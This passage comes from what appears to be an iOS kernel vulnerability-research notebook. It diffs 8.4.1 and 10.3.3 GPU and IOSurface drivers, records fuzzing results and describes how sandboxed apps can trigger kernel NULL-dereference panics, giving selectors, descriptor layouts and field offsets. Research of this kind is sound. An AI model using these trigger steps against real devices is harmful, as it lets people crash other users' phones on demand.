stock sandbox (kernel DoS).

### IOSurface selector map

8.4.1 (`0x8053cf80`, 12 entries) vs 10.3.3 (`0x8066bf7c`, 30 entries).
The first operations map as:

| 8.4.1 sel | 10.3.3 sel | in / out | worker 8.4.1 → 10.3.3 |
|---|---|---|---|
| 0 create | 0 | any/0x548 → any/0x3c8 | 0x8053820d → 0x80666784 |
| 1 release(idx) | 1 | 1 scalar | 0x80538a98 → (scalar) |
| 2 {idx,h} | 2 | 0xc/0x548 → 0xc/0x3c8 | 0x80538afc → 0x80667070 |
| 3 | 3 | 0xc/4 | 0x80538bbc → 0x80667168 |
| 4 | (removed) | 0xc/0x548 | 0x80538c38 |
| 5 | (removed) | 0xc/4 | 0x80538d04 |
| 6 | 4 | 1 scalar/0x548 | 0x80538d84 → 0x806671e8 |
| 7 set_handle | 5 | 2 scalars | 0x80538e08 → 0x80667278 |
| 8 | 6 | 0x20/0x548 | 0x80538e4c → ... |
| 9 | 7 | 2 scalars/0x548 | 0x80538f68 → ... |
| 10 | 8 | 1/1 scalar | 0x80539058 → ... |
| 11 | 10? | any/0 | 0x8053909c → ... |

Worker diffs:

* **sel2/sel3**: essentially unchanged.  Same bounds check on the client
  table index, same provider-vtable calls, same output-size checks.
* **sel4** (`0x80538c38`, in 0xc, out 0x548): after a provider method call
  succeeds, it writes

  ```
  r1 = idx5 = in[2]*5
  r1 = out + idx5*8
  out[0x6c + in[2]*40] = method_result
  ```

  There is **no bounds check on `in[2]` in the worker**.  If the provider
  method (surface object vtable slot 0x54) accepts an out-of-range index,
  this is a 4-byte out-of-bounds write into the kernel heap past the
  0x548-byte structureOutput buffer.
* 10.3.3 has **no `add ..., lsl #3`** pattern in IOSurface at all — the
  sel4/sel5 operations were removed/redesigned, so the write does not
  exist in the later build.

### Why sel4 is still a lead, not a confirmed bug

The write only executes when the provider method at vtable+0x54 returns
success.  On-device (stock sandbox) I created both BGRA and two-plane
`420f` surfaces, installed them via sel6, confirmed sel2 with the right
handle, tried sel3 (lock) first, and brute-forced both u32 fields with
values 0..7 and the handle — **every sel4 call returned
`0xE00002C2`**, so the method rejected the request and the write never
ran.  Reaching it needs the real semantics of the `IOSurfaceClient`
provider method (the object at `[surface+0x18]`, created by provider
vtable+0x34c), which is not documented and whose vtable I could not
isolate cleanly from the dense function-pointer tables.

So: **one confirmed fixed bug (GPU null deref), one unconfirmed
OOB-write lead (IOSurface sel4)**.  Next step for the lead is to identify
the `IOSurfaceClient` vtable/method (or drive the API with a real
multi-plane surface produced by a stock framework) and see whether the
index is validated.

### VXD diff

`sel2` (MPEG4) is 0x86c→0x854 and the protocol changed, but the checks
are the same or stricter; 10.3.3 adds a `base+offset < base+size`
overflow check.  The unchecked count-indexed copies to `structOut`
persist in 10.3.3, so that was not a fixed bug.

### 45.1 Additional digs (all negative)

**IOSurface sel4 gate.** Tried, on the stock sandbox:
* both fields brute-forced 0..0xff / 0..40 in both orders;
* the correct sel2 handle from sel6;
* all words of the sel2 output as candidate cookies;
* sel3 (`{idx,handle,0..3}`) before sel4;
* BGRA and 2-plane `420f` surfaces, installed via sel6 and confirmed
  with sel2.

Every sel4 call returned `0xE00002C2`.  The provider method at
`[surface+0x18]->vtable+0x54` rejects the request, so the
`out[0x6c + idx*40]` write is not reachable with these inputs.  Lead
remains unconfirmed.

**IOSurface release UAF.** `sel1` (release) does unlink and release the
surface but leaves the client-table slot; a following `sel2` on the same
slot returns `0xE00002C2`, not a crash.  No trivial UAF; either the slot
is invalidated elsewhere or the table reference keeps the object alive.

**JPEG 10.3.3 diff.** 10.3.3 table at `0x808f1998` (24-byte entries):
sel1 startDecoder 0x58/0x58, sel3 startEncoder 0x58/0x58, **sel4
startEncoderExt 0x1000/0x1000** (8.4.1: 0xd8/0xd8).  The early
validation is the same (quality `(v&0xfffe)<10`, nonzero
resolutions, pixelsX <= 0x10000, `(pixelsY-1) < 0x10000`, nonzero
job words); no new bound on the struct body was found in the first
pass.  The struct-size redesign is noted as a lead, not a bug.

**Provider vtable.** `IOSurfaceRoot::createSurface` is `0x80534b08`; it
looks up/creates the `IOSurface` object from the parsed properties and
returns it as `[surface+0x18]`.  The class vtable is still not isolated
from the dense `__DATA` pointer tables, which is what blocks the sel4
analysis.


---

## 46. Both follow-ups: IOSurface vtable traced, Accel check confirmed, 2026-11-15

### IOSurface sel4 lead — closed as *not* a bug

The object at `[surface+0x18]` is the `IOSurface` kernel object.  Its
vtable methods are at `0x80533bcc` / `0x80533cc4` and both start with:

```
ldr r1, [this+0x80]     ; plane count
cmp r1, index
bls  fail               ; index >= count -> 0xE00002C2
```

So `in[2]` *is* validated.  Our surfaces had zero planes, which is why
every sel4 call failed at that check.  The parser caps the plane count
at **32** (init writes `0x20` / max index `0x1f` at 0x80536bf8-0x80536c0e).
For index 31 the worker writes 4 bytes at
`0x6c + 31*40 = 0x544`, exactly inside the 0x548-byte output buffer.
Index 32 is rejected.  **No OOB write; the lead is dead.**

### IOAcceleratorFamily 0x82 command — a second confirmed missing check

10.3.3 adds, in the `0x82` branch of the sel0 dispatcher:

```
0x80d1c030  ldr   r0, [r5, #0x34]   ; in[0x34]
0x80d1c032  cmp   r0, fp            ; fp = queue->[0x80]
0x80d1c034  bhs   fail
```

8.4.1 has no such check: it stores `in[0x34]` straight into
`queue->[0x84]` (0x80ab8f84).  That is a genuine 8.4.1→10.3.3
hardening of a user-controlled queue index.

Impact is currently untestable: the `0x82` path first looks up a
channel/queue by `in[0x30]` from `provider->[0xa4]`.  On a fresh
SGX type-0 UC that lookup returns NULL (no GL channel exists), and
8.4.1 returns success without doing anything.  On-device, every
`0x82` call with `in[0x34]` = 0..0xffffffff returned 0 and did not
panic; the poisoned index never reached a live queue.  Reaching it
needs a fully initialised GPU channel, i.e. the same setup blocker as
the other accelerator paths.

### AppleKeyStore diff

10.3.3's `AppleKeyStore` kext is much larger and has merged
**AppleCredentialManager 125.60.1** (hundreds of new ACM strings and
symbols).  The diff is dominated by the new ACM subsystem; no clear
keybag length/bounds fix was identifiable in the first pass.

### Summary of the 8.4.1→10.3.3 diff

* **Confirmed fixed bugs reachable from the stock sandbox**
  1. IOAcceleratorFamily `clientMemoryForType` NULL deref (kernel panic).
  2. IOAcceleratorFamily sel0 `0x82` missing queue-index bound
     (unreachable without a live GPU channel).
* **Closed**: IOSurface sel4 OOB-write lead (plane index is checked and
  capped at 32; the write fits).
* **No clear fix**: VXD sel2 checks, JPEG `startEncoderExt` rewrite,
  AppleKeyStore/ACM merge.


---

## 47. GPU channel initialization: GL works, but the 0x82 class is separate, 2026-11-15

I built a real EAGL/GLES context in-process (OpenGL ES 2.0
IMGSGX543-115.5) and hooked `IOServiceOpen` / `IOConnect*Method` with
CydiaSubstrate to capture the GL driver's SGX user clients.

Observed connections and protocol:

| conn | open type | calls seen |
|---|---|---|
| 0x0b07 | 1 | `sel2` (no struct), `sel0` |
| 0x1103 | 2 | `sel0` with 96-byte struct, `sel0x102` |
| 0x1303 | 0 (GL driver) | `sel2` with **0x88-byte struct** (`{0,0x10,0,...}`) |
| 0x150b | 0 (ours) | `sel0` with 0x200-byte structs (our q82 calls) |

So the GL driver's context UC uses **selector 2** with a 0x88-byte
command struct, not the `sel0` dispatcher that contains the `0x82`
command.  Calling `sel0 0x82` on the captured GL connection still
returns success without doing anything, and on our own type-0
connection it also no-ops: the channel array `provider->[0xa4]` is
empty because no channel was created through that class's own
`0x00/0x40/0x80/0xc0` commands.

The `0x82` missing check is therefore real but **not reachable with a
GL-created channel**: it belongs to a different UC class/selector than
the one the GL driver uses.  Reaching it needs a channel created via
the `sel0` class's own setup commands, which the GL driver never sends.

The hook infrastructure is reusable: it gives us the real GL `sel2`
0x88 protocol, which is a new stock-reachable parser surface for the
next target.


---

## 48. GL sel2 fuzz + sel0 channel-create attempt — both negative, 2026-11-15

### GL sel2 0x88 parser (fresh context, in-flight mutation)

The GL driver's first `sel2` on its type-0 connection is a one-shot
context-create with a 0x88-byte struct `{0x00, 0x10, 0...}`.  Replaying
it after context creation always returns `0xE00002C2`, so I mutated it
**in flight** in the `IOConnectCallMethod` hook, before the kernel saw
it, on a fresh GL context per run.

* Single-byte 0xff at offsets 0,4,8,16,24,32,40,48,56,64,72,80,88,
  96,104,112,120,128,132: all returned `0` except offset 4
  (`0x10` field) which returned `0xE00002C2`.
* 4-byte `0xffffffff` at offsets 0,4,8,16,32,48,64,80,96,112,128:
  same result.
* One run SIGSEGV'd in the **userland GL driver**, not the kernel; the
  device stayed up and no panic log was produced.

No kernel bug found in this parser with these mutations.

### sel0 channel-create path

On our own type-0 UC, commands `0x00` / `0x40` with
`in[4]=0x700` and `in[0x40]/in[0x44]` over {0, 0x1000, 0xffffffff}
all returned `0` with a zeroed 0x1000-byte output.  Nothing was
created; a following `0x82` with indices 0..3 still returned `0` and
wrote nothing.  The `0x80/0xc0` path was equally inert.

Conclusion: the `sel0` command class that contains the `0x82` missing
check is **not driven by the GL stack** (which uses `sel2` on a
different UC class), and its create commands do not produce a channel
from any input we can construct.  The `0x82` check is a real
8.4.1→10.3.3 fix, but it is not reachable through the stock GL/Accel
paths we can exercise.


---

## 49. NEW: stock-reachable kernel panic in IMGSGX543RC2 via the shared
##     client's surface descriptor, 2026-11-15

### Summary

The type-2 SGX user client (`IMGSGXSharedUserClient`, openable by a
stock-sandboxed third-party app) accepts a 112-byte surface descriptor
through selector `0x100`.  A degenerate geometry in that descriptor
(e.g. width `0xffffffff`, or any size that makes the computed buffer
size zero) leaves the two-entry surface array at `[context+0x24]`
uninitialised, and the driver dereferences the NULL entry:

```
0x80ad3b00  ldr r1, [r0, #0x24]      ; surface[0] = NULL
0x80ad3b02  ldr r5, [r0, #0x2c]
0x80ad3b04  ldr r0, [r1, #0x3c]      ; fault, far = 0x3c
0x80ad3b06  ldr r0, [r0, #0x3c]
```

This is a plain kernel NULL dereference — a **DoS, not a memory
corruption primitive**.

### Reaching selector 0x100 without any hook

The GL driver's own type-2 connection performs a fixed four-call
handshake before the descriptor call.  Captured with
`poc/gpuhook3.c` (hex dump of every SGX `IOConnect*Method`):

```
METHOD sel=0x000  in[96]  = A96      -> 0
STRUCT sel=0x102  in[0]   out[4]     -> 3
METHOD sel=0x000  in[96]  = B96      -> 0
STRUCT sel=0x100  in[112] out[4]     -> 3
```

`A96`/`B96`/`D112` are captured verbatim in `/tmp/arrs.h` and embedded in
`poc/gpu_sgx3.c`.  The handshake is static: no pointers need to be valid
in the calling process, and `A96`/`B96` include GL's own scratch values
(`0x445ab918`, `0x146d1b00`, …) that the kernel merely copies.

`poc/gpu_sgx3.c` opens `SGXDriver543RC2` with type 2 itself, replays the
handshake, and sends the descriptor — **no CydiaSubstrate, no
`DYLD_INSERT_LIBRARIES`**.  Under the real stock container sandbox
(`sandbox_init(/tmp/profile.sb)`, uid 501) all four calls return 0.

Descriptor layout (`D112`, 112 bytes on the wire):

| off | value | meaning (inferred) |
|-----|-------|--------------------|
| 0x00 | 0 | flags |
| 0x04 | w | width (tile-counted: `(w+31)>>5`) |
| 0x08 | h | height |
| 0x0c | 1 | plane / surface count selector |

### Panics

Three separate boots, all `pc` = unslid `0x80ad3b04`, `far` = `0x3c`:

| trigger | slide | file |
|---|---|---|
| GL in-flight mutation, off 4 = `0xffffffff` | 0x15c00000 | `sgx_rt_143525.panic.ips` |
| own process, handshake replay, off 4 = `0xffffffff` | 0x09800000 | `sgx_rt_replay_144437.panic.ips` |
| same, under uid 501 + stock sandbox | 0x09800000 | `sgx_rt_wffffffff_144756.panic.ips` |
| own process, first call w=h=0x100000 | 0x21000000 | `sgx_rt_overflow_145419.panic.ips` |

In the replay panic the panicked task is `pid 554: sgx3c` (1 thread,
161 pages) — i.e. the ordinary calling process, not a helper.

### Why it is not exploitable as r/w (checked)

* `0x80ad3890` computes several sizes from the tile counts, with 32-bit
  `mul`/`muls` chains at `0x80ad39d4`, `0x80ad3a7a`, `0x80ad3a8c`,
  `0x80ad3aa6`; these can wrap.
* But selector `0x100` **does not allocate the backing at call time**.
  Free physical pages (`host_statistics`/`HOST_VM_INFO`) are identical
  before and after three 4096×4096 surface descriptors (552 MB → 552 MB,
  `poc/gpu_mem.c`).  Only geometry metadata is recorded.
* A selector sweep of the type-2 client (`poc/gpu_sweep.c`, 0x0–0x140,
  scalar arity 0 and 2) shows every selector except `0x0`, `0x3`,
  `0x100`, `0x102` returns `kIOReturnUnsupported`; there is no
  map/lock/read entry point on this client (`IOConnectMapMemory` returns
  `0xE00002C2` for types 0–15, `poc/gpu_map4.c`).
* The `0x100` handler's equality test at `0x80ad3af8`
  (`cmp r8,[r4+0x104]`, old size vs new size) is what selects the
  crashing branch: when the computed size equals the previously stored
  one on a fresh context (both 0), the driver assumes surfaces already
  exist and dereferences them.  Repeating a normal geometry merely
  re-runs the initialisation (ids increment 1,2,3,
  `poc/gpu_two.c`), so there is no stale-pointer reuse to convert into
  a UAF.

Turning the tile-math overflow into an OOB write would require GPU
command submission against a wrapped-geometry surface, i.e. driving the
type-0 `IMGSGXGLContext` command ring ourselves.  That is the remaining
open work; nothing in this section demonstrates it.

### Not a 10.3.3 regression

The same unguarded sequence exists in the 10.3.3 SGX kext at
`0x80d34ebc`/`0x80d34ec0` (10.3.3 `__TEXT` base `0x80d2e000`), byte for
byte identical apart from register allocation:

```
0x80d34ebc  ldr r1, [r0, #0x24]
0x80d34ebe  ldr r5, [r0, #0x2c]
0x80d34ec0  ldr r0, [r1, #0x3c]
0x80d34ec2  ldr r0, [r0, #0x3c]
```

So this is a long-standing missing NULL check, not a fix introduced
after 8.4.1.  No public report of this specific SGX shared-client
descriptor panic was found (search: IMGSGX / SGXDriver / 8.4.1 graphics
null pointer); the public record covers the generic IOAccelerator
"basic payload → NULL pointer" class (Talos), which is a different
driver family.

### Impact

Stock-sandboxed app → kernel panic on demand.  Same threat-model value
as §44 (`clientMemoryForType`) and no better: DoS only.


---

## 50. IMGSGXGLContext bring-up and raw submission — negative for r/w, 2026-11-15

### The GL driver's bring-up, captured exactly

Hooking `IOServiceOpen`, `IOConnectMapMemory` and every
`IOConnect*Method` variant during a real EAGL draw shows the whole
sequence (no async or notification-port calls are used):

```
OPEN  svc=SGXDriver543RC2 task=<self> type=1   (IOAccelDevice)
STRUCT sel=2   in=0   out=608     -> device/event info
STRUCT sel=0   in=0   out=32      -> 0x100
OPEN  type=2                                  (IMGSGXSharedUserClient)
OPEN  type=0                                  (IMGSGXGLContext)
MAP   conn=type0 mt=0 opt=1 -> 0x8000 bytes    (command ring)
MAP   conn=type0 mt=2 opt=1 -> 0x1000 bytes
MAP   conn=type0 mt=1 opt=1 -> 0x1000 bytes
STRUCT sel=2 (136 bytes) -> the driver writes its command stream
                           into the mt=0 mapping first
```

Two real command buffers were dumped from the mt=0 mapping
(`/tmp/arrs3.h`, `CAP0`/`CAP1`, 0xc00 bytes each): a ~0x20-byte
flush header, then the 0x88-byte submission descriptor
`{0, 8, 0x130, 0, 0x1d0, 0, 0x34, 0, ..., 0xa80}` and the command
table at +0x100 (`id/flags` pairs `0x00010002, 0x00140102, …`).

### Standalone replay fails, and why

`poc/gpu_stage.c` replays the sequence call for call.  Opens and the
type-1 calls succeed (`poc/gpustage3.c` prints the same 608-byte
device-info blob with the `IOAccelDeviceTestEventBasic` string), but
`IOConnectMapMemory(mt=0)` on our own context panics at the **§44**
site (`0x80aad390`, `[this+0x138] == NULL`, `far = 0`).

`IOAccelContext` fills the map-path capacity fields from the device
object at open time:

```
0x80aac4e8  ldr.w r2, [r0, #0x588]    ; capacity
0x80aac4ee  str.w r2, [r4, #0x13c]
0x80aac4f2  ldr.w r3, [r0, #0x58c]
0x80aac4fa  str.w r3, [r4, #0x140]
```

On our client both arrive as 0, so the first map takes the early-out
`0x80aad13e (cmp r8,sb; bhs)` straight into the missing-null-check
epilogue.  The GL process's own client has these set, i.e. some device
state that libGPUSupport establishes is not reproduced by the public
calls the hook observes.

A second, *different* unchecked NULL shows up intermittently in the
same open path (1 of 3 runs): `IOServiceOpen(type 0)` faults at
unslid `0x80aace3a`, `ldr.w r1,[r5,#0x88]` with `r5 = 0` after a failed
object lookup (`0x80abef44`), `far = 0x88`
(`artifacts/evidence/panics/accel_ctxopen_151511.panic.ips`).  Same
family as §44, still a DoS, and flaky.

### Raw submission on a live context only (root + hook)

`poc/gpuhook8.c` exports `gpu_submit(desc, buf, len, out)` which copies
a buffer into the captured mt=0 mapping and calls the real
`IOConnectCallStructMethod(conn, 2, …)`.  With a live EAGL context
(`poc/gpucraft.c`) this returns `kr = 0` for:

* the captured CAP1 verbatim,
* descriptor words `[4]`, `[8]`, `[0x10]`, `[0x18]`, `[0x30]` set to
  `0xffffffff` (and `[0x30] = 0x10000`, past the 0x8000 mapping),
* command-table and header words overwritten with `0xffffffff`,
* an all-`0xff` 0xc00-byte buffer.

Corrupting GL's *own* buffer in flight (one byte at +0x104 on the
second submit) also changes nothing: the draw still completes with
`glError=0` and the same pixel.  So the user client does not parse the
ring synchronously at `sel 2`; the GPU consumes it, and the
`processHardwareCommand` / `validateRenderCommand` / `validateBind`
parsers (strings at 0x80adbe09/0x80adbbf6/0x80adc0b3) run on that
consumption path, behind a doorbell the hook does not reproduce.

### Conclusion

* No kernel r/w.  The interesting validator code is real but is not
  reachable with attacker-chosen bytes from a stock app: a stock app
  can only let the GL driver build the stream, and the driver does not
  emit attacker-controlled object ids/sizes.
* The bring-up work is still useful: it pins the exact mappings
  (0x8000/0x1000/0x1000), the 0x88 descriptor layout and two further
  unchecked NULL dereferences in the open/map path (DoS family of §44).
* Root + hook gives a submission primitive, but only on a context whose
  state was created by the real driver in the same process.


### Follow-up: kick and doorbell (added 2026-11-15)

The type-0 client's `sel 0` (scalar arity 0) is the flush/kick that the GL
driver issues after each `sel 2`; calling it after our own submission
returns 0.  With kick applied:

* two consecutive submissions of an all-`0xff` 0xc00-byte buffer,
  descriptor fields left intact, both `kr = 0`, kick `kr = 0`,
  no panic, no GPU reset;
* the same with descriptor words `4/8/0x10/0x18/0x30 = 0xffffffff`,
  `kr = 0`, no panic.

So the ring contents are still not parsed in a way we can observe, even
with the flush.  Writing a candidate doorbell to the mt=2 mapping
(`((volatile u32*)aux2)[0] = 1`) faults in **userland** with SIGBUS
(rc 138): the mt=1/mt=2 pages handed to the app are not writable, so the
doorbell is not reachable through the mapping either.  That ends the
black-box route into `processHardwareCommand` from a stock app; the GPU
consumes the ring and the kernel parser runs on a path we cannot arm.


---

## 51. The kernel does parse the submitted command buffer — status oracle and
##     one more unchecked NULL, 2026-11-15

### Correction to §50

§50 said the ring contents were "not parsed in a way we can observe".
That was wrong: I was only looking at `kr` and at `out[0]`.  The 400-byte
structure returned by `sel 2` carries the validation result:

```
out[0] = 8                 (version/count)
out[4] = status            0 = accepted, 0xfffffffb (-5) = rejected
out[8] = flags             0x80000000 set on rejection
out[0x10], out[0x38] ...   addresses of the driver's own structures
```

An all-`0xff` command buffer therefore *was* rejected, with status -5.
The earlier "mutations are accepted" reading came from looking only at
`kr` (which is always 0; the real result is `out[4]`).

Also note: status is **sticky per context**.  Mutating a client-created
context's buffer leaves it in the -5 state, so a re-submit of good data
still reports -5.  Every measurement below is therefore one fresh
process → one EAGL context → one submission, with `out[4]` read
immediately.

### Per-field result (CAP1 with one 4-byte word set to 0xffffffff)

| offset | CAP1 value | status | note |
|---|---|---|---|
| 0x00 | 0x1ffc | 0 | ignored |
| 0x04 | 0x1ffc | 0 | ignored |
| 0x08 | 0x77 | 0 | ignored |
| 0x0c | 0 | 0 | ignored |
| 0x10 | 0x20100 | **-5** | checked |
| 0x14 | 0 | 0 | ignored |
| 0x18 | 0x738000 | **-5** | checked |
| 0x1c | 0 | 0 | ignored |
| 0x20 | 0 | 0 | ignored |
| 0x24 | 9 | **-5** | command count, checked |
| 0x28 | 0xfc | **panic** | render-target id/offset |
| 0x2c | 0xe4 | 0 | ignored at this offset |
| 0x30 | 0x18 | 0 | ignored |
| 0x34 | 0x1c4 | 0 | ignored |
| 0x38 | 1 | **-5** | checked |
| 0x3c | 0xb | 0 | ignored |

So the command header is `{0x10: type/size, 0x18: ..., 0x24: count,
0x28: render target, 0x38: ...}` — the first three are validated, the
render-target field is not.

### New panic: unchecked render-target lookup

Setting `+0x28` to `0xffffffff` gives a kernel abort at unslid
`0x80ad24e6` (`artifact: sgx_rttable_153523.panic.ips`), slide
0x0de00000, `fault_addr = 0x3c`, `r4 = 0`:

```
0x80ad24d6  ldr  r1, [sp, #0x10]
0x80ad24dc  ldr  r4, [sp, #0x1c]    ; render-target object, never set
0x80ad24e6  ldr  r0, [r4, #0x3c]    ; fault, r4 == 0
0x80ad24e8  ldr  r0, [r0, #0x18]
0x80ad24ea  bl   0x80ad5e80
```

The object at `[sp+0x1c]` is only assigned at `0x80ad24b4` when a
three-way condition holds (`previous == 0 && r4 != 0 &&
(sl & 0xf00) == 0x500`).  When a command carries a bogus render-target
id, the loop never sets it, yet the epilogue still dereferences it.  It
is a plain NULL dereference of a driver-owned pointer — DoS, no
attacker-controlled value reaches r4 (the lookup returns 0 for the bad
id).

### Stock reachability

These fields are in the command stream that only the GL driver builds;
a stock app cannot place `0xffffffff` at `+0x28`.  To turn this into a
stock-reachable bug the *driver* would have to emit that value, i.e. a
GL-API-visible state that yields a render-target id the driver has not
created.  Nothing in the sweep suggests that: the ids are driver-owned
and bounded by the surfaces it allocated.

Still, the finding corrects the §50 conclusion and gives a working
oracle: any future fuzzing of this path can now distinguish "rejected"
(status -5) from "accepted" (0) and from "parser fell over" (panic),
one submission per process.


---

## 52. Command-type dispatch and a size-truncation lead, 2026-11-15

The GL-context command entry point is `0x80ad3064`:

```
0x80ad3070  ldrh r0, [r5, #0xc]
0x80ad3076  add.w r0, r1(#-0x80), r0, lsr #8
0x80ad307a  cmp r0, #3
0x80ad307c  bls dispatch          ; tbb at 0x80ad3096
```

so the high byte of the halfword at `cmd+0xc` minus `0x80` selects four
handlers (types 0x80..0x83); anything else tail-calls the device vtable
slot `[dev]->0x3ac` (unknown-command path).

Type 0 goes to `0x80ad2e3c`, which bounds the payload at `0x400`
(`cmp r5,#0x400; bls ok`) and then to the copy at `0x80ad2d90`:

* `r2 <= 3`  -> "vendor payload way too small";
* type byte `*(cmd + [cmd+0x10]) == 2` requires `r2 == 0x7c`, then copies
  0x7c bytes from `cmd + [cmd+0x10]` to `dest+0x16c`;
* type byte == 1 requires `r2 == 0xe4` and calls `0x80ad2140`;
* anything else -> "unknown command type".

Before that, three sub-ranges are sized and checked through the
kernel-side helper `0x80aad471` (reached via the stub at `0x80ada678`):

```
0x80ad30ae  ldrd r0, r1, [r6, #0x14]
0x80ad30b6  add  r0, r1                 ; 32-bit sum
0x80ad30ba  uxtah r0, r8, r0            ; r8 = 0xb, **truncates to 16 bits**
0x80ad30be  ubfx r2, r0, #2, #0x10      ; size = (0xb + (sum & 0xffff)) >> 2
0x80ad30c4  bl   0x80ada678

0x80ad30cc  ldrd r0, r1, [r6, #0xc]
0x80ad30d0  add.w r0, r1, r0, lsl #3    ; 32-bit, can wrap
0x80ad30d6  uxtah r0, r8, r0            ; **truncates to 16 bits**
0x80ad30da  ubfx r2, r0, #2, #0x10
0x80ad30e0  bl   0x80ada678
```

Both size computations drop the high 16 bits of a 32-bit arithmetic
result before the range check.  If the two 16-bit fields at `r6+0x14`
and `r6+0x18` are chosen so their sum is a multiple of 0x10000, the
checked size collapses to `0xb >> 2 = 2` regardless of the real extent.
Whether that mismatch is later exploitable depends on whether the same
fields are used untruncated by the copy path in `0x80ad2d90` /
`0x80ad2140`; that is the next thing to read, and the `out[4]` oracle
from §51 makes it testable one submission at a time.


---

## 53. Resource/RT lookup is bounds-checked; no bypass in the table, 2026-11-15

The lookup that returns the object dereferenced in §51 is
`0x80ad1f94` → `0x80aba885`:

```
0x80aba884  ldr r0, [r0, #0x28]      ; table
0x80aba886  ldr r3, [r0, #0x14]      ; count
0x80aba888  cmp r3, r1               ; id
0x80aba88a  bls  -> return 0 (NULL)
0x80aba88c  ldr r0, [r0, #0x10]      ; array
0x80aba88e  ldr r0, [r0, r1, lsl #2] ; array[id]
```

so the id is bounded by `count`.  The §51 panic happens because the
*caller* (0x80ad24e6) dereferences the NULL instead of checking it;
the lookup itself is sound.  A per-process sweep with the `out[4]`
oracle over the batch header and the command table (0x100..0x13c, one
process per submission) gives:

* 0x100..0x118: accepted (status 0) — preamble fields the validator
  does not read;
* 0x11c..0x13c (the 8-byte command entries): rejected with status
  **-2** for every entry — the id/flags checks fire;
* 0x24 (command count), 0x10, 0x18, 0x38: rejected with status -5.

No value produced "accepted with an inconsistent id", and no mutation
other than 0x28 panicked.  Combined with §51 this says the per-command
resource/RT path is validated; the only hole found in it is the
missing NULL check, which is a DoS.


---

## 54. Remaining GPU client surfaces are empty; no r/w, 2026-11-15

* **Type-1 (`IOAccelDevice`) selector sweep.**  After the two bring-up
  calls (`sel 2` → 608-byte device info, `sel 0` → 32 bytes), selectors
  1..0x40 return `kIOReturnUnsupported` (`0xE00002C7`) for both struct
  and scalar arity.  The device client exposes exactly the two methods
  the GL stack uses — there is no hidden allocate/map surface.
  (`poc/gpu_dev.c`; a second `sel 0` on the same connection kills the
  caller with SIGSEGV in the userspace stub.)
* **Extreme GL parameters.**  `glDrawArrays` with 0x10000, 0x10001 and
  0x7fffffff vertices (VBO of 1024), `glDrawElements` with 0x7fffffff
  indices, and `glBufferData` with 0x10000000 / 0xffffffff bytes all
  complete with `glError = 0` and no kernel fault.  The driver clamps or
  drops the offending values before a hardware command is built.
  (`poc/gpu_ext.c`.)
* **Stock-API target churn.**  300 × delete-attached-renderbuffer, 200 ×
  delete-bound-framebuffer, 100 × shared-RB deletion: no kernel fault,
  only the expected `GL_INVALID_OPERATION`.  (`poc/gpu_uaf.c`.)

Conclusion for the GPU stack: every client surface reachable from a
stock sandbox has been swept, its commands are validated at the points
documented in §49–§53, and the four defects found are missing-NULL
checks (DoS).  No kernel read/write primitive was obtained.  The
truncation noted in §52 remains untested because no way was found to
place the required field pair into a batch from userspace.


---

## 55. Exhaustive IOMFB shape scan and IOSurface create fuzz — no r/w, 2026-11-15

### IOMFB method shapes

Brute-forced every selector 0..0x3a over (scalarIn 0..3) × (structIn
0/4/8/…/0x1000, 31 values) × (scalarOut 0..2) × (structOut
0/4/8/…/0x1000, 21 values) under the stock profile.  Result: **no
selector accepts a non-zero structure input or output size**, and the
only callable-with-zero set is the same nine selectors from §10
(13, 20, 23, 26, 36, 37, 38, 39, 53) plus selector 5, which returns
`kIOReturnError` for every shape.  The IOMFB interface is effectively
closed to a stock app at this build.

### IOSurface create boundary fuzz

Structured randoms of width/height/bytesPerRow/allocSize/pixelFormat/
elementWidth plus an optional `IOSurfacePlaneInfo` dict, drawn from 32-bit
boundary constants.  Every combination that mattered was rejected with
`kIOReturnBadArgument`; the only kernel abort during the run was a
**jetsam OOM panic** (`memorystatus_jetsam_thread: no victim! available
pages:205`, `2026-11-15-155901.panic.ips`), i.e. resource exhaustion from
the fuzzer's own surfaces, not a memory-safety defect.  Deliberate probes
of `width=0xfffffffe, height=4, bpr=1024` with and without `AllocSize`
are rejected.  The earlier "accepted huge width" reading was a misread of
output words for request fields; retested directly and rejected.

Net: the stock-reachable IOSurface create path validates its geometry
against 32-bit overflow, and no OOB or OOM-independent crash was found.


## 56. 10.3.3 WebKit research baseline (no jailbreak)

Device: iPhone5,1, 10.3.3 14G60, stock, unjailbroken. Safari UA captured from the
device: `AppleWebKit/603.3.8 ... Mobile/14G60 Safari/602.1`, 2 cores, 320x568 @2x.

Delivery loop (no signing, no jailbreak):
- `lab/webkit/server.py` serves `pocs/` on the LAN (Mac <LAN-IP>:8080) and logs
  every hit + beacon to `hits.jsonl` (UA, path, POST body).
- Device opens a URL in Safari; cases run in sandboxed iframes; each case beacons
  `case`/`after` so a WebContent crash shows as a `case` with no matching `after`.
- `pull_crashes.sh` harvests crash reports from the device with `idevicecrashreport
  -k -e` (works unjailbroken); `idevicesyslog`/`iproxy` available for live logs.

Results so far:
- Smoke corpus (`gen_cases.py`, 53 cases, 14 families): 53/53 executed, 0 crashes.
- Matrix corpus (`gen_matrix.py`, ~1500 cases) ready; runner `pocs/run.html` has
  resume (`?start=N`), per-case completion polling, 1.5 s hang timeout, and
  auto-reload every 400 cases.

Known constraint: the 10.3.3 rootfs is encrypted and `iPhone5,1/14G60` keys are not
in the public key sets, so the exact JavaScriptCore binary is not yet available for
static offset work; stage 1 is black-box bug hunting on the real engine.

Next: run the matrix corpus, triage `case`-without-`after` failures and hang
signals, then minimise anything that reproduces.

## 57. 10.3.3 jailbreak achieved (sockH3lix), root access

Device state: iPhone5,1, 10.3.3 14G60, **jailbroken** with sockH3lix (h3lix fork,
socket/tfp0 exploit). Kernel 16.7.0 (xnu-3789.70.16~4). Cydia + MobileSubstrate
present. Semi-untethered: re-run the app after each reboot.

Exploit log (syslog, `lab/h3lix_syslog.txt`): looking up offset -> running exploit
-> patching kernel -> fetching/remapping sandbox -> setting Marijuan.. ->
i_can_has_debugger -> remounting rootfs -> enabled patches -> installing files.

Access:
- OpenSSH installed via Cydia; host keys were missing (`sshd: no hostkeys
  available`), fixed with a local Cydia repo package (`lab/repo/build_repo.py`,
  v1.0.1 generated ssh_host_{key,rsa_key,dsa_key}).
- Persistent daemon `/Library/LaunchDaemons/com.lab.sshd.plist` (Label
  com.lab.sshd, /usr/sbin/sshd -p 22), loaded via launchctl; the stock
  `com.openssh.sshd` launchd job was unloaded (its sshd-keygen-wrapper path
  never produced a working listener).
- Key auth installed at /var/root/.ssh/authorized_keys; private key kept at
  `lab/keys/labkey` (mode 600).
- Connect: `iproxy 2222 22` then
